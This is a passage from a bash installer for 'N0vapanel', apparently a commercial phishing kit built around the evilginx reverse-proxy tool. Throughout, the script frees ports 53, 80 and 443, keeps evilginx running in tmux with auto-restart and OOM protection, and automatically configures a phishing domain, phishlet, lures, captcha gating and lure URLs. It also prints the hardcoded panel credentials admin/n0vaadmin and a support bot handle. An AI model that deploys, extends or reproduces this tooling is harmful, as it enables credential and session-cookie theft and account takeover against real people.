        sed -i '/^DNSStubListener=/d' /etc/systemd/resolved.conf
        echo "DNSStubListener=no" >> /etc/systemd/resolved.conf
    fi
    for SVC in systemd-resolved dnsmasq named bind9 unbound; do
        if systemctl is-active --quiet "$SVC" 2>/dev/null; then
            log_info "Stopping $SVC..."
            systemctl stop "$SVC"    > /dev/null 2>&1 || true
            systemctl disable "$SVC" > /dev/null 2>&1 || true
            log_success "$SVC stopped + disabled"
        fi
    done
    kill_port 53

    local NS_WAITED=0
    while lsof -ti :53 &>/dev/null && [[ $NS_WAITED -lt 10 ]]; do
        log_info "Waiting for port 53 to be released... (${NS_WAITED}s)"
        sleep 1
        NS_WAITED=$((NS_WAITED + 1))
    done
    if lsof -ti :53 &>/dev/null; then
        log_warn "Port 53 still in use after 10s — evilginx DNS may fail to bind. Check: lsof -i :53"
    else
        log_success "Port 53 confirmed free"
    fi

    # ── Port 80 — HTTP (needed for Let's Encrypt ACME challenge) ───────────
    for SVC in apache2 nginx lighttpd caddy; do
        if systemctl is-active --quiet "$SVC" 2>/dev/null; then
            log_info "Stopping $SVC (holds port 80)..."
            systemctl stop "$SVC" > /dev/null 2>&1 || true
            log_success "$SVC stopped"
        fi
    done
    kill_port 80

    # ── Port 443 — HTTPS ──────────────────────────────────────────────────────
    kill_port 443

    # Write a direct resolv.conf — remove any symlink to the stub resolver
    rm -f /etc/resolv.conf
    printf 'nameserver 8.8.8.8\nnameserver 1.1.1.1\n' > /etc/resolv.conf
    log_success "Nameserver: 8.8.8.8 / 1.1.1.1"

    mark_done "nameserver"
}

# ─────────────────────────────────────────────────────────────────────────────
setup_firewall() {
    already_done "firewall" && { log_info "Firewall: already configured"; return; }
    log_step "Configuring Firewall"
    ufw allow 22/tcp  comment "SSH"        > /dev/null 2>&1
    ufw allow 80/tcp  comment "HTTP"       > /dev/null 2>&1
    ufw allow 443/tcp comment "HTTPS"      > /dev/null 2>&1
    ufw allow 53/udp  comment "DNS"        > /dev/null 2>&1
    ufw allow 5001/tcp comment "N0vapanel" > /dev/null 2>&1
    ufw --force enable                     > /dev/null 2>&1
    log_success "Ports open: 22, 53, 80, 443, 5001"
    mark_done "firewall"
}

# ─────────────────────────────────────────────────────────────────────────────
start_panel() {
    log_step "Starting N0vapanel via PM2"

    if [[ ! -d "$PANEL_DIR" ]]; then
        log_warn "panel/ directory not found — skipping panel startup"
        return
    fi

    cd "$PANEL_DIR"

    # ── Install PM2 if missing ────────────────────────────────────────────────
    if ! command -v pm2 &>/dev/null; then
        log_info "Installing PM2..."
        npm install -g pm2 --silent
        pm2 startup --auto-confirm 2>/dev/null | tail -1 | bash > /dev/null 2>&1 || true
    fi

    # ── Always stop + delete any existing N0vapanel entry ────────────────────
    if pm2 list 2>/dev/null | grep -q "N0vapanel"; then
        log_info "Stopping existing N0vapanel PM2 process..."
        pm2 delete N0vapanel > /dev/null 2>&1 || true
        sleep 1
    fi

    # ── Free port 5001 in case anything else grabbed it ──────────────────────
    kill_port 5001

    # ── Install node_modules if needed ───────────────────────────────────────
    if [[ ! -d node_modules ]]; then
        log_info "Running npm install (first time, ~1 minute)..."
        npm install --silent || log_error "npm install failed"
    fi

    # ── Fresh start ───────────────────────────────────────────────────────────
    EVILGINX_DB_PATH="$DB_PATH" pm2 start npm --name N0vapanel -- run dev > /dev/null 2>&1
    pm2 save > /dev/null 2>&1
    log_success "N0vapanel started → http://$VPS_IP:5001"

    cd "$SCRIPT_DIR"
    mark_done "panel"
}

# ─────────────────────────────────────────────────────────────────────────────
wait_for_evilginx() {
    local TIMEOUT="${EVILGINX_READY_TIMEOUT:-0}"
    local ELAPSED=0
    local READY_PATTERN="loading phishlets|Loaded [0-9]+ phishlet|evilginx - Ready|http server|dns server|https server|bound to"
    if [[ "$TIMEOUT" =~ ^[0-9]+$ ]] && (( TIMEOUT > 0 )); then
        log_info "Waiting for evilginx to be ready (up to ${TIMEOUT}s)..."
    else
        TIMEOUT=0
        log_info "Waiting for evilginx to be ready (no timeout)..."
    fi
    while true; do
        if ! tmux has-session -t evilginx 2>/dev/null; then
            log_error "Evilginx tmux session died unexpectedly. Check /tmp/evilginx_output.log"
        fi
        if grep -qiE "$READY_PATTERN" /tmp/evilginx_output.log 2>/dev/null; then
            echo ""
            log_success "Evilginx is ready (${ELAPSED}s)"
            return 0
        fi
        if (( ELAPSED > 0 && ELAPSED % 30 == 0 )); then
            echo ""
            LAST_LINE=$(tail -1 /tmp/evilginx_output.log 2>/dev/null | tr -d '\r' || echo "no output yet")
            log_info "Last output: $LAST_LINE"
        fi
        sleep 2
        ELAPSED=$((ELAPSED + 2))
        if (( TIMEOUT > 0 )); then
            echo -ne "  ${BLUE}⏳ ${ELAPSED}s / ${TIMEOUT}s ...${NC}\r"
            if (( ELAPSED >= TIMEOUT )); then
                break
            fi
        else
            echo -ne "  ${BLUE}⏳ ${ELAPSED}s ...${NC}\r"
        fi
    done
    echo ""
    log_warn "Evilginx readiness signal not detected after ${TIMEOUT}s"
    log_warn "Last log output:"
    tail -5 /tmp/evilginx_output.log 2>/dev/null | while read -r line; do
        log_warn "  $line"
    done
    echo ""
    read -rp "$(echo -e "${YELLOW}Continue with configuration anyway? [y/N]: ${NC}")" SKIP_WAIT
    if [[ "${SKIP_WAIT:-N}" =~ ^[Yy]$ ]]; then
        log_warn "Skipping — evilginx may not be fully ready, config commands might not apply"
        return 0
    else
        log_error "Aborting. Check 'tmux attach -t evilginx' and re-run install to resume."
    fi
}

# ─────────────────────────────────────────────────────────────────────────────
start_evilginx() {
    already_done "evilginx" && {
        if tmux has-session -t evilginx 2>/dev/null; then
            log_info "Evilginx: already running in tmux"
            return
        fi
        log_warn "Evilginx checkpoint exists but session is gone — relaunching"
    }
    log_step "Launching Evilginx in Tmux Session"

    # ── Kill any existing tmux session named evilginx ────────────────────────
    tmux kill-session -t evilginx 2>/dev/null || true
    sleep 1

    # Kill any orphan evilginx processes
    if pgrep -f "./evilginx" > /dev/null 2>&1; then
        log_info "Killing orphan evilginx processes..."
        pkill -9 -f "./evilginx" 2>/dev/null || true
        sleep 1
    fi

    # Clear the output log
    > /tmp/evilginx_output.log

    # ── Build a minimal, robust wrapper (no traps) ───────────────────────────
    EG_WRAPPER="$SCRIPT_DIR/.run_evilginx.sh"
    cat > "$EG_WRAPPER" << 'WRAPPER'
#!/usr/bin/env bash
cd "SCRIPT_DIR_PLACEHOLDER"
while true; do
    ./evilginx -p "PHISHLETS_PLACEHOLDER" -t "REDIRECTORS_PLACEHOLDER"
    EXIT_CODE=$?
    echo "$(date): Evilginx exited with code $EXIT_CODE, restarting in 7 seconds..." >> /tmp/evilginx_wrapper.log
    sleep 7
done
WRAPPER

    # Substitute actual paths
    sed -i "s|SCRIPT_DIR_PLACEHOLDER|$SCRIPT_DIR|g"           "$EG_WRAPPER"
    sed -i "s|PHISHLETS_PLACEHOLDER|$PHISHLETS_DIR|g"         "$EG_WRAPPER"
    sed -i "s|REDIRECTORS_PLACEHOLDER|$REDIRECTORS_DIR|g"     "$EG_WRAPPER"
    chmod +x "$EG_WRAPPER"

    # ── Launch in tmux with live logging ─────────────────────────────────────
    tmux new-session -d -s evilginx "bash $EG_WRAPPER 2>&1 | tee -a /tmp/evilginx_output.log"

    sleep 2

    # Verify session started
    if ! tmux has-session -t evilginx 2>/dev/null; then
        log_error "Tmux session failed to start. Is tmux installed?"
    fi
    log_success "Evilginx tmux session created — attach with: tmux attach -t evilginx"

    # OOM protection
    EG_PID=$(pgrep -f "./evilginx" | head -1 || true)
    [[ -n "$EG_PID" ]] && {
        echo -300 > /proc/"$EG_PID"/oom_score_adj 2>/dev/null || true
        log_info "OOM protection applied → PID $EG_PID"
    }

    wait_for_evilginx
    mark_done "evilginx"
}

# ─────────────────────────────────────────────────────────────────────────────
configure_evilginx() {
    already_done "configure" && { log_info "Evilginx: already configured"; return; }
    if [[ ! "${AUTO_CONFIG_EG:-0}" =~ ^(1|true|TRUE|yes|YES)$ ]]; then
        log_info "Skipping auto-config (manual mode)."
        log_info "Set AUTO_CONFIG_EG=1 to re-enable automatic evilginx config commands."
        mark_done "configure"; return
    fi
    log_step "Auto-Configuring Evilginx"

    if ! tmux has-session -t evilginx 2>/dev/null; then
        log_error "Evilginx tmux session not found. Cannot configure. Run install again."
    fi

    capture_eg_pane() {
        local LINES="${1:-220}"
        tmux capture-pane -pt evilginx -S "-$LINES" 2>/dev/null || true
    }

    send_eg() {
        local CMD="$1"
        local WAIT="${2:-2}"
        log_info "→ $CMD"
        tmux send-keys -t evilginx "$CMD" Enter
        sleep "$WAIT"
    }

    apply_and_verify_config() {
        local SET_CMD="$1"
        local KEY="$2"
        local EXPECTED="$3"
        local ATTEMPTS="${4:-3}"
        local TRY=1
        local SNAPSHOT=""

        while (( TRY <= ATTEMPTS )); do
            send_eg "$SET_CMD"
            send_eg "config" 1
            SNAPSHOT="$(capture_eg_pane 260)"
            if awk -v k="$KEY" -v v="$EXPECTED" '
                BEGIN { kl=tolower(k); vl=tolower(v); ok=0 }
                {
                    line=tolower($0)
                    if (index(line, kl) && index(line, vl)) { ok=1 }
                }
                END { exit(ok ? 0 : 1) }
            ' <<< "$SNAPSHOT"; then
                log_success "Verified $KEY = $EXPECTED"
                return 0
            fi
            log_warn "Could not verify '$KEY' on attempt $TRY/$ATTEMPTS"
            TRY=$((TRY + 1))
            sleep 1
        done
        return 1
    }

    if ! apply_and_verify_config "config ipv4 $VPS_IP" "ipv4" "$VPS_IP"; then
        log_warn "Auto-config verification failed (ipv4). Leaving evilginx for manual configuration."
        mark_done "configure"; return
    fi
    if ! apply_and_verify_config "config domain $PHISH_DOMAIN" "domain" "$PHISH_DOMAIN"; then
        log_warn "Auto-config verification failed (domain). Leaving evilginx for manual configuration."
        mark_done "configure"; return
    fi
    AUTOCERT="${AUTOCERT:-on}"
    if ! apply_and_verify_config "config autocert $AUTOCERT" "autocert" "$AUTOCERT"; then
        log_warn "Could not verify autocert mode. Continuing in manual-safe mode."
        mark_done "configure"; return
    fi

    # ── Detect phishlet name from the first .yaml file in phishlets/ ──────────
    PHISHLET_FILE=$(find "$PHISHLETS_DIR" -maxdepth 1 -name "*.yaml" | head -1)
    if [[ -z "$PHISHLET_FILE" ]]; then
        log_warn "No .yaml phishlet files found in $PHISHLETS_DIR"
        log_warn "Skipping phishlet/lure setup — add a phishlet yaml and re-run or configure manually"
        if [[ "$CAPTCHA_TYPE" == "turnstile" && -n "${TURNSTILE_SITE:-}" ]]; then
            send_eg "config turnstile_sitekey $TURNSTILE_SITE"
            [[ -n "${TURNSTILE_SECRET:-}" ]] && send_eg "config turnstile_privkey $TURNSTILE_SECRET"
        elif [[ "$CAPTCHA_TYPE" == "recaptcha" && -n "${GOOGLE_SITE:-}" ]]; then
            send_eg "config recaptcha_sitekey $GOOGLE_SITE"
            [[ -n "${GOOGLE_SECRET:-}" ]] && send_eg "config recaptcha_privkey $GOOGLE_SECRET"
        fi
        log_success "Evilginx partially configured (no phishlet)"
        mark_done "configure"
        return
    fi
    PHISHLET_NAME=$(basename "$PHISHLET_FILE" .yaml)
    log_info "Detected phishlet: $PHISHLET_NAME"

    # ── Auto-detect landing subdomain from phishlet yaml ─────────────────────
    LANDING_SUB=$(python3 -c "
import yaml, sys
try:
    data = yaml.safe_load(open('$PHISHLET_FILE'))
    for h in data.get('proxy_hosts', []):
        if h.get('is_landing') and h.get('phish_sub'):
            print(h['phish_sub']); sys.exit(0)
except: pass
sys.exit(1)
" 2>/dev/null || true)

    if [[ -n "$LANDING_SUB" ]]; then
        LURE_HOSTNAME="${LANDING_SUB}.${PHISH_DOMAIN}"
        log_success "Landing subdomain: $LANDING_SUB → lure hostname: $LURE_HOSTNAME"
    else
        LURE_HOSTNAME="$PHISH_DOMAIN"
        log_warn "Could not detect landing subdomain — using root domain: $LURE_HOSTNAME"
    fi

    send_eg "phishlets hostname $PHISHLET_NAME $PHISH_DOMAIN"
    send_eg "phishlets enable $PHISHLET_NAME"

    send_eg "lures delete all"
    sleep 0.5

    send_eg "lures create $PHISHLET_NAME"
    sleep 0.5
    send_eg "lures" 1
    LURES_SNAPSHOT="$(capture_eg_pane 260)"
    LURE_ID="$(awk -v p="$PHISHLET_NAME" '
        BEGIN { pl=tolower(p); id="" }
        {
            line=tolower($0)
            if (index(line, pl)) {
                for (i=1; i<=NF; i++) {
                    if ($i ~ /^[0-9]+$/) {
                        id=$i
                        break
                    }
                }
            }
        }
        END { if (id != "") print id; else print "0" }
    ' <<< "$LURES_SNAPSHOT")"
    [[ "$LURE_ID" =~ ^[0-9]+$ ]] || LURE_ID="0"
    log_info "Using lure id: $LURE_ID"

    send_eg "lures edit $LURE_ID hostname $LURE_HOSTNAME"

    REDIRECTOR_NAME="${TURNSTILE_DIR:+$(basename "$TURNSTILE_DIR")}"
    REDIRECTOR_NAME="${REDIRECTOR_NAME:-main}"
    send_eg "lures edit $LURE_ID redirector $REDIRECTOR_NAME"

    if [[ "$CAPTCHA_TYPE" == "turnstile" && -n "${TURNSTILE_SITE:-}" ]]; then
        apply_and_verify_config "config turnstile_sitekey $TURNSTILE_SITE" "turnstile_sitekey" "$TURNSTILE_SITE" || true
        [[ -n "${TURNSTILE_SECRET:-}" ]] && apply_and_verify_config "config turnstile_privkey $TURNSTILE_SECRET" "turnstile_privkey" "$TURNSTILE_SECRET" || true
    elif [[ "$CAPTCHA_TYPE" == "recaptcha" && -n "${GOOGLE_SITE:-}" ]]; then
        apply_and_verify_config "config recaptcha_sitekey $GOOGLE_SITE" "recaptcha_sitekey" "$GOOGLE_SITE" || true
        [[ -n "${GOOGLE_SECRET:-}" ]] && apply_and_verify_config "config recaptcha_privkey $GOOGLE_SECRET" "recaptcha_privkey" "$GOOGLE_SECRET" || true
    fi

    sleep 1
    send_eg "lures get-url $LURE_ID"
    sleep 2
    log_success "Evilginx configured (phishlet: $PHISHLET_NAME)"
    mark_done "configure"
}

# ─────────────────────────────────────────────────────────────────────────────
cleanup_state() {
    rm -f "$STATE_FILE" "$STATE_FILE.steps"
}

# ─────────────────────────────────────────────────────────────────────────────
display_summary() {
    echo -e "\n${GREEN}${BOLD}╔══════════════════════════════════════════════╗"
    echo -e "║       N0vapanel Installation Complete!       ║"
    echo -e "╚══════════════════════════════════════════════╝${NC}"

    echo -e "\n${YELLOW}${BOLD}N0vapanel Dashboard:${NC}"
    echo -e "  ${GREEN}URL:${NC}    http://${VPS_IP}:5001"
    echo -e "  ${RED}User:${NC}   admin"
    echo -e "  ${RED}Pass:${NC}   n0vaadmin"

    echo -e "\n${YELLOW}${BOLD}Evilginx:${NC}"
    echo -e "  ${GREEN}Tmux:${NC}   tmux attach -t evilginx"
    echo -e "  ${GREEN}Domain:${NC}  $PHISH_DOMAIN"
    echo -e "  ${GREEN}IP:${NC}      $VPS_IP"

    echo -e "\n${YELLOW}${BOLD}SSL:${NC}"
    if [[ "${AUTOCERT:-on}" == "off" ]]; then
        CERT_SITE_DIR="$HOME/.evilginx/crt/sites/${PHISH_DOMAIN}"
        if [[ -s "$CERT_SITE_DIR/fullchain.pem" && -s "$CERT_SITE_DIR/privkey.pem" ]]; then
            echo -e "  ${GREEN}Mode:${NC}   Cloudflare Origin Certificate (Full strict)"
            echo -e "  ${GREEN}Cert:${NC}   $CERT_SITE_DIR/fullchain.pem"
            echo -e "  ${GREEN}Key:${NC}    $CERT_SITE_DIR/privkey.pem"
        else
            echo -e "  ${YELLOW}Mode:${NC}   Cloudflare (autocert OFF) — cert not yet installed"
            echo -e "  ${CYAN}Manually save your cert/key to:${NC}"
            echo -e "    $CERT_SITE_DIR/fullchain.pem"
            echo -e "    $CERT_SITE_DIR/privkey.pem"
        fi
    else
        echo -e "  ${GREEN}Mode:${NC}   Automatic via evilginx CertMagic (Let's Encrypt)"
        echo -e "  ${CYAN}Certs fetched when phishlet enabled — port 80 must be open and DNS pointed at this VPS.${NC}"
    fi

    echo -e "\n${YELLOW}${BOLD}Captcha:${NC}"
    echo -e "  ${GREEN}Type:${NC}   $CAPTCHA_TYPE"
    [[ "$CAPTCHA_TYPE" == "turnstile" ]] && echo -e "  ${GREEN}Site key:${NC} ${TURNSTILE_SITE:0:16}..."
    [[ "$CAPTCHA_TYPE" == "recaptcha" ]] && echo -e "  ${GREEN}Site key:${NC} ${GOOGLE_SITE:0:16}..."
    echo -e "  ${CYAN}Manage keys anytime in the panel → Config tab${NC}"

    echo -e "\n${YELLOW}${BOLD}Memory:${NC}"
    free -h | awk '/Mem|Swap/ {printf "  %-5s %s used / %s total\n", $1, $3, $2}'

    echo -e "\n${YELLOW}${BOLD}PM2:${NC}"
    echo -e "  pm2 logs N0vapanel       — live panel logs"
    echo -e "  pm2 restart N0vapanel    — restart panel"
    echo -e "  pm2 stop N0vapanel       — stop panel"

    echo -e "\n${YELLOW}${BOLD}Lure URL:${NC}"
    echo -e "  tmux attach -t evilginx  →  type:  lures get-url 0"

    echo -e "\n${CYAN}Support: @N0vasupportbot${NC}\n"
}

# ─────────────────────────────────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────────────────────────────────
collect_inputs
fix_line_endings
unpack_bundles
setup_swap
install_packages
install_go
install_node
build_evilginx
prepare_dirs
write_captcha_config
inject_captcha_keys
setup_cf_cert
setup_nameserver
setup_firewall
start_panel
start_evilginx
configure_evilginx
cleanup_state
display_summary